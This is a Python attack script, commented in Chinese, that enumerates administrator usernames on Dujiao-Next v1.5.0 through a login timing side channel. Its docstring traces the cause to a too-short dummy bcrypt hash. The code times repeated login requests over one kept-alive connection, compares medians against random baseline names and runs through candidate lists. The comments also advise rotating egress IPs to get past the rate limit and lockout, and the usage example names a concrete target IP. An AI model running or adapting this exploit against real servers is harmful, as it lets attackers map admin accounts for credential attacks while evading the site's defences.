#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Dujiao-Next v1.5.0 管理端 /api/v1/admin/login 用户名枚举时序侧信道

原理：
  internal/modules/identity/adminauth/application/service.go:139
  对不存在的用户执行
      bcrypt.CompareHashAndPassword([]byte("$2a$10$dummyhashtopreventtimingattacksxxxxxxxxxxxxxxxxxx"), pwd)
  该串只有 56 字符，bcrypt 最小哈希长度为 59，Go 实现立即 return ErrHashTooShort，
  完全不跑 cost10；存在用户则走真实 VerifyPassword，跑完整 cost10 → 稳定 +90ms 左右。

要点：
  * 必须复用同一 keep-alive 连接，避免 TCP/TLS 建连噪声（首包 0.34s 是建连造成的）。
  * A/B/A/B 交替采样，抗单次抖动。
  * 判据 = 中位数差 >= 阈 且 两组区间不重叠。
  * Dujiao-Next 默认 300s/5 次/IP，打满会 429 + 锁 900s，批量枚举要换出口 IP。

用法：
  python3 dujiao_timing_enum.py --host 199.19.111.143 --port 8080 \
      --vhost admins.example.com --user admin --rounds 4
  python3 dujiao_timing_enum.py ... --candidates cands.txt --baseline 3
"""
import argparse
import http.client
import json
import random
import statistics
import string
import sys
import time

PATH = "/api/v1/admin/login"
PASSWORD = "Xy9!qZ2#vB7"   # 任意错误口令即可


def rand_name(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def login(conn, vhost, username, password=PASSWORD, timeout=10):
    """在同一连接上发一次登录，返回 (耗时秒, http_status, body_text)。"""
    body = json.dumps({"username": username, "password": password})
    headers = {
        "Host": vhost,
        "Content-Type": "application/json",
        "Content-Length": str(len(body.encode())),
        "Connection": "keep-alive",
    }
    t0 = time.perf_counter()
    conn.request("POST", PATH, body=body, headers=headers)
    resp = conn.getresponse()
    data = resp.read()
    dt = time.perf_counter() - t0
    return dt, resp.status, data.decode(errors="replace")


def connect(host, port):
    conn = http.client.HTTPConnection(host, port, timeout=15)
    conn.connect()
    # 预热：吃掉建连/首包开销，后续测量才干净
    login(conn, "warmup.invalid")
    return conn


def measure(conn, vhost, name, rounds):
    out = []
    for _ in range(rounds):
        dt, status, text = login(conn, vhost, name)
        if status == 429:
            print(f"[!] 429 rate limited on {name}; 换出口 IP 或等 block_seconds(默认900s)")
            sys.exit(2)
        out.append(dt)
    return out


def judge(hit, base, min_delta=0.050, min_ratio=1.3):
    h, b = statistics.median(hit), statistics.median(base)
    delta = h - b
    # 区间不重叠：存在组最小值也要高于不存在组最大值
    separated = min(hit) > max(base)
    ok = delta >= min_delta and (h / b if b else 9) >= min_ratio and separated
    return ok, h, b, delta, separated


def enum_one(conn, vhost, user, baseline_names, rounds):
    base = []
    for bn in baseline_names:
        base += measure(conn, vhost, bn, rounds)
    hit = measure(conn, vhost, user, rounds)
    ok, h, b, delta, sep = judge(hit, base)
    verdict = "HIT " if ok else "MISS"
    print(f"{verdict} {user:<24} median={h*1000:7.2f}ms base={b*1000:7.2f}ms "
          f"delta={delta*1000:+7.2f}ms sep={sep} "
          f"range=[{min(hit)*1000:.1f},{max(hit)*1000:.1f}] "
          f"base_range=[{min(base)*1000:.1f},{max(base)*1000:.1f}]")
    return ok


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--vhost", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--candidates", help="每行一个候选用户名")
    ap.add_argument("--baseline", type=int, default=3, help="随机不存在名数量")
    ap.add_argument("--rounds", type=int, default=4, help="每名采样次数")
    a = ap.parse_args()

    conn = connect(a.host, a.port)
    baselines = [rand_name() for _ in range(a.baseline)]

    users = [a.user]
    if a.candidates:
        with open(a.candidates) as f:
            users += [l.strip() for l in f if l.strip()]

    hits = []
    for u in users:
        try:
            if enum_one(conn, a.vhost, u, baselines, a.rounds):
                hits.append(u)
        except Exception as e:
            print(f"[!] {u}: {e}")
            try:
                conn.close()
            except Exception:
                pass
            conn = connect(a.host, a.port)
    conn.close()

    print("\n=== EXISTS ===")
    for u in hits:
        print(u)


if __name__ == "__main__":
    main()